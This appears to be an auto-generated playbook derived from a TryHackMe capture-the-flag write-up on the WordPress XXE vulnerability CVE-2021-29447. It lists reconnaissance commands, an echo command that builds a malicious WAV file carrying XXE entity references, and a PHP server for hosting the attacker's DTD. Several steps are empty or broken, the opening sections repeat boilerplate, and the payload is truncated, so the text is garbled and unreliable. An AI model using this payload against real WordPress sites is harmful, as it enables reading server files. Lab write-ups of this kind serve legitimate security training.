# Wordpress CVE 202129447

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-476B2FF09D5B80D1`
> Repository: Slowdeb/Tryhackme
> Original path: Wordpress-CVE-202129447.md
> Source: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/Wordpress-CVE-202129447.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xxe`
**Platform:** Wordpress CVE 202129447.md
**Difficulty:** medium

## Description

Public wordpress cve 202129447.md write-up for Wordpress CVE 202129447.

## Concept

Public wordpress cve 202129447.md write-up for Wordpress CVE 202129447.

## Objective

Reproduce the documented solution for Wordpress CVE 202129447 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, gobuster, netcat, file, john

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -p- wordpress.thm -oN nmap.txt

-sV → Probe open ports to determine service
-sC → Scan using the default set of scripts
-p- → Scan all ports
-oN → Save the ouput of the scan in a file
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gobuster dir --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt --url http://wordpress.thm -x .txt,.log,.php,.html
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
echo -en 'RIFF\xb8\x00\x00\x00WAVEiXML\x7b\x00\x00\x00%remote;%init;%trick;]>\x00' > payload.wav
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:

" >

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** php -S 0.0.0.0:8000

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:

## Source

- Repository: `Slowdeb/Tryhackme`
- Path: `Wordpress-CVE-202129447.md`
- Commit: `807db1d1d877ac045e0523a5e2aa5c4c3f273452`
- URL: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/Wordpress-CVE-202129447.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
